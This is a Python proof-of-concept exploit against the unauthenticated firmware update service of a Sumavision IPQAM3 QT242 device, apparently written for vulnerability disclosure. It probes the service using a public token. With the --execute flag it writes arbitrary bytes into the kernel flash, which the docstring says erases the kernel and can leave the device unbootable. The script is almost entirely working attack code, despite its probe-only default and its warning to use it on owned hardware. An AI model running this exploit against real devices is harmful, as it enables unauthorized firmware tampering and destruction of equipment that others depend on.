#!/usr/bin/env python3
"""PoC for Firmware ID B04-20 - Sumavision IPQAM3 QT242 V4.2.3 (VxWorks 5.5.1, ARM926EJS).

Unauthenticated, unsigned online-update service on TCP 1023 (kernel task "tUpdata", handler 0x2018f0f8).
The only check is an sscanf() of the first line against
    "Updata dm642 rom, device : IPQAM3.0, filesize = %d."
i.e. the public token "IPQAM3.0" (printed in the shipped onlineupdata.bat) and a size bound.  The bytes that
follow are erased into the kernel flash region (0x10020000, 7 x 128 KiB) and the device resets.

!!! Use only on hardware / a VM you own and are allowed to test.
    Default mode is PROBE-ONLY: it sends the header and, after "Start receive data!", closes the socket
    without any payload (the service then answers "Receive Error!" and keeps running - per disassembly).
    --execute sends PAYLOAD: this ERASES the kernel region.  Unless PAYLOAD is a valid vendor image the
    device will not boot again until recovered (bootloader recovery mode, see the vendor manual).
"""
import argparse
import socket
import sys
import time

TOKEN_HDR = b"Updata dm642 rom, device : %s, filesize = %d."
PAYLOAD = (b"QT242-PoC-2026 " * 8)[:64]          # 64 arbitrary bytes (even length: written as 32 half-words)


def drain(sock, idle=1.5, total=20.0):
    sock.settimeout(idle)
    buf, t0 = b"", time.time()
    while time.time() - t0 < total:
        try:
            d = sock.recv(4096)
        except socket.timeout:
            break
        if not d:
            break
        buf += d
    return buf


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("host", help="IP address of the device / QEMU hostfwd endpoint")
    ap.add_argument("port", type=int, nargs="?", default=1023)
    ap.add_argument("--token", default="IPQAM3.0", help="device token (IPQAM3.0 = kernel image, IPQAM3.0_loader = bootloader)")
    ap.add_argument("--size", type=int, default=len(PAYLOAD), help="filesize announced in the header (<= 0xE0000, <= 0x3000 for _loader)")
    ap.add_argument("--execute", action="store_true", help="really send the payload (erases flash!)")
    a = ap.parse_args()

    # 1) negative control: a token that is not the published one
    s = socket.create_connection((a.host, a.port), timeout=5)
    s.sendall(TOKEN_HDR % (b"IPQAM9.9", a.size))
    r = drain(s)
    print("wrong token  -> %r" % r)
    s.close()
    if b"File size error" not in r:
        print("unexpected reply to the wrong token; is this the IPQAM3.0 update service?")
    time.sleep(1.5)                                # service: close, taskDelay(1000), accept() again

    # 2) the public token
    s = socket.create_connection((a.host, a.port), timeout=5)
    s.sendall(TOKEN_HDR % (a.token.encode(), a.size))
    r = drain(s)
    print("public token -> %r" % r)
    if b"Start receive data!" not in r:
        print("service did not accept the header; nothing written")
        return 2
    if not a.execute:
        print("probe-only: closing without payload (no flash write). Use --execute to send %d bytes." % len(PAYLOAD))
        s.close()
        return 0

    # 3) arbitrary bytes -> erased + written to flash, then reset
    s.sendall(PAYLOAD)
    r = drain(s, idle=3.0)
    print("payload      -> %r" % r)
    s.close()
    return 0 if b"Updata done" in r else 1


if __name__ == "__main__":
    sys.exit(main())
